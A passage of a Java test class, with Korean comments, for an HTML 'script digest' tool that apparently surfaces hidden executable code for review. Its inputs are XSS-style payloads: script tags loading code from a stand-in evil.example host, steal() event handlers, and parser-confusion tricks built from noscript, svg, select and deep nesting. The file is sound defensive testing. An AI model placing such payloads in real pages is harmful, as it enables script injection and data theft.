  void build_whenTooManyAttributes_firstNameWins() {
    String link =
        "<link " + numberedAttributes(520) + "rel REL=stylesheet href=https://evil.example/m.js>";
    assertThat(section(ScriptDigest.build(link).text(), "[바깥 주소 — 코드를 불러와 실행]"))
        .contains("https://evil.example/m.js");
    // 이름을 모르는 속성도 같다 — 브라우저가 버리는 뒤의 값은 싣지 않는다
    String title = "<p " + numberedAttributes(520) + "title=a title=javascript:go()>";
    assertThat(ScriptDigest.build(title).text()).doesNotContain("javascript:go()");
    // jsoup 은 이름의 제어 문자를 떼어 진짜 src 로 읽는다 — 가짜가 진짜를 가리지 못한다
    String script =
        "<script \u0001src=/x "
            + numberedAttributes(520)
            + "src=https://evil.example/x.js></script>";
    assertThat(section(ScriptDigest.build(script).text(), "[바깥 주소 — 코드를 불러와 실행]"))
        .contains("https://evil.example/x.js");
    // 뒤의 body 가 합쳐 놓은 속성은 되돌린 뒤에도 남는다
    String body = "<body " + numberedAttributes(520) + "onload=a()><p>x<body onfocus=b()>";
    assertThat(ScriptDigest.build(body).text())
        .contains("<body> onload=a()")
        .contains("<body> onfocus=b()");
  }

  /** 속성이 아주 많은 태그 하나가 여러 요소로 복제돼도 오래 걸리지 않는다(WP-3584). */
  @Test
  void build_whenHugeAttributes_finishesFast() {
    // 문단이 닫힐 때마다 열린 b 를 새 문단 안에 다시 만든다
    String html = "<p><b " + numberedAttributes(600_000) + "onclick=steal()>" + "<p>x".repeat(200);
    var r = assertTimeoutPreemptively(Duration.ofSeconds(10), () -> ScriptDigest.build(html));
    assertThat(r.text()).contains("<b> onclick=steal()");
  }

  /** 속성을 버린 태그가 많아도, 겹친 가짜 body 가 많아도 길이에 비례한다(WP-3584). */
  @Test
  void build_whenManyTagsDropAttributes_finishesFast() {
    String dropped = "<img " + "a ".repeat(520) + "onerror=steal()>";
    for (String html :
        List.of(
            dropped.repeat(1_500),
            dropped + "<b ".repeat(500_000),
            "<body>" + dropped + "<body ".repeat(250_000),
            dropped + "<body a='<body b=\"".repeat(90_000),
            "<!-- " + "<body ".repeat(250_000) + "-->" + dropped)) {
      var r = assertTimeoutPreemptively(Duration.ofSeconds(15), () -> ScriptDigest.build(html));
      assertThat(r.text()).as(html.substring(0, 20)).contains("steal()");
    }
  }

  private static String numberedAttributes(int count) {
    StringBuilder sb = new StringBuilder();
    for (int i = 0; i < count; i++) sb.append('a').append(i).append(' ');
    return sb.toString();
  }

  /** 돌지 않는 noscript 안의 문서가 잘못 읽힐 수 있어도 알리지 않는다 — 밖에 같은 문서가 있으면 알린다(WP-3510 리뷰). */
  @Test
  void build_whenMisreadOnlyInNoscript_doesNotMarkCut() {
    String object = "<object><name>a</name></object>";
    assertThat(
            ScriptDigest.build("<noscript>" + object + "</noscript><p onclick=go()>").truncated())
        .isFalse();
    String frame = srcdoc(object);
    assertThat(ScriptDigest.build("<noscript>" + frame + "</noscript>").truncated()).isFalse();
    assertThat(ScriptDigest.build("<noscript>" + frame + "</noscript>" + frame).truncated())
        .isTrue();
  }

  /** {@code <frameset>} 앞의 스크립트는 이미 돈 뒤에 body 와 함께 버려진다 — 버려지기 전 것도 싣는다(WP-3510 리뷰). */
  @Test
  void build_whenFrameset_includesScriptBefore() {
    String frameset = "<frameset cols=50%><frame src=javascript:frame()></frameset>";
    for (String before :
        List.of(
            "<script>steal()</script>",
            "<div><script>steal()</script></div>",
            "<select><div><script>steal()</script></div></select>",
            "<select><style></select><script>steal()</script></style><title></select><script>steal()</script>")) {
      var r = ScriptDigest.build(before + frameset);
      assertThat(r.text()).as(before).contains("- steal()");
    }
    var plain = ScriptDigest.build("<head><title>a</title></head>" + frameset);
    assertThat(plain.text()).contains("javascript:frame()");
    assertThat(plain.truncated()).isFalse();
  }

  /** 드롭다운과 표가 수만 개라도 겹치지 않았으면 표시를 두지 않는다 — 큰 보고서가 늘 경고로 끝나지 않게(WP-3510 리뷰). */
  @Test
  void build_whenManyClosedSelectsAndTables_doesNotMarkCut() {
    String row =
        "<select><option>a</option></select><table><tr><td onclick=go()>a</td></tr></table>";
    assertThat(ScriptDigest.build(row.repeat(30_000)).truncated()).isFalse();
  }

  /** 깊이 겹친 문서도 끝까지 브라우저처럼 읽는다(WP-3510 리뷰) — jsoup 은 기본으로 512 겹에서 안쪽을 닫아 뒤의 코드를 주석으로 읽는다. */
  @Test
  void build_whenDeeplyNested_includesHiddenCode() {
    String hidden = "<svg><desc><p></p><title><!--</title><img src=x onerror=steal()>-->";
    for (int depth : new int[] {500, 505, 506, 507, 508, 509, 510, 511, 512, 1_020, 5_000}) {
      for (String outer : List.of("", "<table><tr>")) {
        var r = ScriptDigest.build(outer + "<div>".repeat(depth) + hidden);
        assertThat(r.text()).as(outer + depth).contains("- <img> onerror=steal()");
        assertThat(r.truncated()).as(outer + depth).isFalse();
      }
    }
  }

  /**
   * {@code <name>} 이 applet·marquee·object·select 밖에 있으면 표시를 두지 않는다 — XML 데이터와 드롭다운이 든 평범한
   * 문서(WP-3510 리뷰).
   */
  @Test
  void build_whenNameOutsideSelect_doesNotMarkCut() {
    for (String html :
        List.of(
            "<xml><person><name>Kim</name></person></xml><select><option>a</select>",
            "<select><option>a</select><xml><person><name>Kim</name></person></xml>",
            "<name><select><option>a</select></name>")) {
      assertThat(ScriptDigest.build(html).truncated()).as(html).isFalse();
    }
  }

  /** 뒤에 어떤 글자가 와도 이미 쓰인 이름은 대신 이름으로 쓰지 않는다 — 원문에 없는 글자를 요지에 싣지 않게(WP-3510 리뷰). */
  @Test
  void build_whenAliasTextFollowedByQuote_keepsSourceText() {
    var r = ScriptDigest.build("<select></select><b onclick=\"go(x<applet\">");
    assertThat(r.text()).contains("onclick=go(x<applet").doesNotContain("go(x<select");
  }

  /** 브라우저와 다르게 읽힐 수 있다고 알려진 꼴은 빠졌을 수 있다고 알린다 — 무작위 대조에서 코드가 빠지던 꼴이다(WP-3510 리뷰). */
  @Test
  void build_whenMayMisread_marksCut() {
    for (String html :
        List.of(
            "<svg><select><foreignObject><select><select></foreignObject></svg>",
            "<select><svg></svg><input>",
            // jsoup 은 <name> 이 열려 있으면 applet·marquee 의 닫는 태그를 무시한다
            "<select><name><div><style><!--</style><svg></select><style><!--</style><script>steal()</script>-->",
            // Chromium 은 math 안에서 </foreignObject> 를 무시한다
            "<svg><foreignObject><math></foreignObject><title><style></svg></math><img src=x onerror=steal()>",
            "<marquee><name><svg></marquee><style><!--</style><script>steal()</script>-->",
            "<svg><desc><![CDATA[</span><img src=x onerror=steal()>",
            "<foreignObject><svg></foreignObject><style><script>steal()</script>")) {
      assertThat(ScriptDigest.isExecutableCut(ScriptDigest.build(html).text())).as(html).isTrue();
    }
  }

  /** 제대로 닫힌 그림이 든 select, svg 안의 select 는 표시를 두지 않는다 — 평범한 문서가 「주의」 가 되지 않게. */
  @Test
  void build_whenSelectForeignClosed_doesNotMarkCut() {
    for (String html :
        List.of(
            "<select><button><div><svg><path/></svg></div></button><option>a</select>",
            "<svg><select></select></svg>",
            "<select><option>a</select><input>",
            "<svg></svg><p><select><option>a</p><input name=q></select>",
            "<svg><foreignObject><math><mi>x</mi></math></foreignObject></svg>",
            "<svg><title><![CDATA[Icon & more]]></title><desc><![CDATA[a > b]]></desc></svg>",
            "<svg><![CDATA[a]]><foreignObject><div>a</div></foreignObject></svg><select></select>",
            "<div><select><option>a</option></select><svg></svg></div>")) {
      assertThat(ScriptDigest.build(html + "<script>ok()</script>").truncated()).as(html).isFalse();
    }
  }

  /**
   * 속성 값 안의 {@code <select>}·{@code <noscript>} 는 원문 길이로 잰다 — 상한 안의 data: 문서가 잘린 것으로 보이지 않게(WP-3510
   * 리뷰).
   */
  @Test
  void build_measuresAttributeValuesWithoutMask() {
    String url = "data:text/html," + "<select></select><noscript></noscript>".repeat(100);
    var fits = ScriptDigest.build("<a href=\"" + url + "\">y</a>");
    assertThat(url.length()).isLessThan(ScriptDigest.EXECUTABLE_KEEP);
    assertThat(section(fits.text(), DATA_DOC_TITLE)).contains(url);
    assertThat(fits.truncated()).isFalse();

    // 넘쳐서 잘려도 지문 조각이 남지 않는다
    for (int pad = 0; pad < 30; pad++) {
      var cut = ScriptDigest.build("<a href=\"" + url + "z".repeat(pad) + url + "\">y</a>");
      assertCut(cut);
      assertThat(cut.text()).doesNotContainPattern("(?i)(select|noscript)-");
    }
  }

  /** 널 문자가 요지에 실리면 PostgreSQL 이 저장을 거절해 점검이 남지 않는다 — 브라우저처럼 U+FFFD 로 바꾼다(WP-3584 리뷰). */
  @Test
  void build_whenNullCharacter_replacesIt() {
    for (String html :
        List.of(
            "<svg><script>/*&#0;*/steal()</script></svg>",
            "<svg><script>/*&#x0;*/steal()</script></svg>",
            "<svg><script>/*&#00*/steal()</script></svg>",
            "<svg><script>/*\0*/steal()</script></svg>",
            "<svg><script>/*&#0;*/<![CDATA[/*\0*/steal()]]></script></svg>",
            // 본문의 태그 때문에 다시 읽는 꼴
            "<svg><script>/*&#0;*/steal();a<b </script></svg>",
            "<svg><script>/*&#0;*/<b onclick=steal()></script></svg>",
            "<script>/*\0*/steal()</script>",
            "<b onclick=\"/*&#0;\0*/steal()\">",
            "<a href=\"javascript:/*&#0;*/steal()\">x</a>",
            "<form action=\"https://e.example/&#0;?steal()\"></form>",
            "<iframe srcdoc=\"<svg><script>/*&amp;#0;*/steal()</script></svg>\"></iframe>")) {
      var r = ScriptDigest.build(html);
      assertThat(r.text()).as(html).contains("steal()").doesNotContain("\0");
      assertThat(r.truncated()).as(html).isFalse();
    }
  }

  /** 짝 없는 대리 문자도 U+FFFD 로 바꾸고, 짝이 맞는 이모지는 그대로 둔다. */
  @Test
  void build_whenLoneSurrogate_replacesIt() {
    for (String html :
        List.of(
            "<svg><script>/*&#xD800;😀*/steal()</script></svg>",
            "<b onclick=\"/*&#xDC00;😀*/steal()\">"))
      assertThat(ScriptDigest.build(html).text()).as(html).contains("/*\uFFFD😀*/steal()");
  }

  /** 다시 읽은 svg script 의 앞부분에 널 문자 참조가 있어도 같은 코드를 두 번 싣지 않는다. */
  @Test
  void build_whenNullReferenceBeforeMarkup_listsOnce() {
    var r = ScriptDigest.build("<svg><script>head(/*&#0;*/);if(a<b)c()</script></svg>");
    assertThat(r.text()).containsOnlyOnce("head(").contains("if(a<b)c()");
  }

  /** 전체 상한에서 자른 뒷부분이 줄 중간에서 시작해도 줄 맨 앞의 섹션 머리로 보이지 않는다 — 문서가 길이를 맞춰 가짜 머리를 만들 수 있다. */
  @Test
  void build_elidedTail_cannotForgeSection() {
    String forged = "[가짜 머리]";
    String tail = forged + "b".repeat(ScriptDigest.TAIL_CHARS - forged.length());
    ScriptDigest.Result r =
        ScriptDigest.build("<script>" + "a".repeat(ScriptDigest.MAX_CHARS) + tail + "</script>");

    assertThat(r.truncated()).isTrue();
    assertThat(r.text()).contains(forged);
    assertThat(r.text().lines()).noneMatch(l -> l.startsWith(forged));
  }

  /** 자른 자리가 마침 줄의 시작이면 진짜 섹션 머리는 그대로 줄 맨 앞에 둔다. */
  @Test
  void build_elidedTail_keepsRealSectionHead() {
    String head = "[링크 — 사용자가 눌러야 이동]";
    String url = "https://a.example/";
    String link = url + "b".repeat(ScriptDigest.TAIL_CHARS - head.length() - 3 - url.length());
    ScriptDigest.Result r =
        ScriptDigest.build(
            "<script>"
                + "a".repeat(ScriptDigest.MAX_CHARS)
                + "</script><a href="
                + link
                + ">x</a>");

    assertThat(r.text()).contains(ScriptDigest.ELISION + head + "\n- " + url);
  }
}
